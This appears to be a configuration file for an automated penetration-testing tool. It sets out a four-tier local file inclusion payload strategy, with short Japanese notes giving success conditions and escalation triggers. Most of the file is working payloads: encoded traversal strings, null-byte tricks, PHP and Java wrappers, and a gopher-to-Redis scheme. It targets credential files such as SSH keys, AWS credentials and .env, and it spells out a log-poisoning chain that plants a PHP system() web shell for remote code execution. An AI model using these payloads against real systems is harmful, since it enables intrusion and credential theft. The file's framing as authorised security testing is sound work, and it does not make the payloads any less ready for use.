---
type: lfi
max_iterations: 4
---

# LFI Refinement Strategy

## Tier 1: Canonical Traversal

```
../../../../etc/passwd
../../../../etc/hosts
..\..\..\..\windows\win.ini
/etc/passwd                           # absolute path
C:\windows\win.ini                    # absolute Windows
```

**成功条件**: oracle signal-a/b/c (file signature)。
**次 tier トリガー**: response == baseline OR `file not found`。

## Tier 2: Encoding / Normalization Bypass

```
# URL encoding
%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd

# Double URL encoding
%252e%252e%252f%252e%252e%252fetc%252fpasswd

# Unicode / overlong UTF-8
..%c0%af..%c0%afetc%c0%afpasswd
..%u002f..%u002fetc%u002fpasswd

# Backslash variant (Windows or normalization quirks)
..%5c..%5c..%5cetc%5cpasswd

# Null byte (older PHP, JSP)
../../../../etc/passwd%00.md
../../../../etc/passwd%00.png
../../../../etc/passwd\x00.md

# Path with current-dir noise
....//....//....//etc/passwd
.//././/././/./etc/passwd
```

**成功条件**: 上記 variant で signature 取得。
**次 tier トリガー**: 全 encoding で baseline と同一。

## Tier 3: Wrappers / Filters / Protocol Schemes

```
# PHP wrappers
php://filter/convert.base64-encode/resource=index.php
php://filter/read=string.rot13/resource=/etc/passwd
data://text/plain;base64,PD9waHAgcGhwaW5mbygpOyA/Pg==
expect://id
phar://uploaded.phar/x

# Java path traversal & file URLs
file:///etc/passwd
file:///c:/windows/win.ini
jar:file:///tmp/x.jar!/META-INF/manifest.mf

# Node / Express
require('/etc/passwd')
?file=/proc/self/environ

# Smuggled scheme
gopher://localhost:6379/
```

**成功条件**: php_wrapper_base64_extraction (signal-d) で `<?php` 復号成功。
**次 tier トリガー**: wrapper も block。

## Tier 4: Depth Search / Log Poisoning / Side-channel

```
# Depth binary search (3, 5, 7, 10, 15)
../etc/passwd
../../etc/passwd
../../../../etc/passwd
../../../../../../etc/passwd
../../../../../../../../etc/passwd

# Absolute path
/etc/passwd
/etc/shadow              # 403 で存在確認
/proc/self/environ       # env vars + secrets
/proc/self/cmdline       # command line
/proc/net/tcp            # listening ports
/var/log/apache2/access.log    # log poisoning candidate
/var/log/nginx/access.log
/home/<user>/.ssh/id_rsa
/root/.aws/credentials

# Log poisoning chain
1) curl  -A "<?php system(\$_GET['c']); ?>"  https://target/  (User-Agent injected to log)
2) /view?file=../../../../var/log/apache2/access.log&c=id  → RCE

# Application-specific config
/var/www/html/.env
/etc/nginx/nginx.conf
WEB-INF/web.xml
config/database.yml
appsettings.json
```

**成功条件**: 任意 depth で signature OR log poisoning 後 RCE 確認。
**尽きたら**: refuted_with_all_tiers。

## Tier Priority Rules

- **path_traversal_stripped (r1)** → Tier 2 (encoding) — normalization が原因
- **chroot_or_allowlist (r2)** → Tier 3 (wrappers) — sandboxed なら filter chain
- **extension_enforced (r3)** → Tier 2 の null byte / double extension
- **blind_lfi_candidate (i1)** → Tier 4 (log poisoning)
- **partial_depth_control (i2)** → Tier 4 (depth search)
- **absolute_path_only (i3)** → Tier 4 直接 (absolute path)

## メモ

- 既知ファイル signature でのみ confirm。secret file は読まない
- log poisoning は responsible disclosure 違反になりうる — 管理者承認下のみ
- PHP wrapper は内部コード公開に直結 → high severity
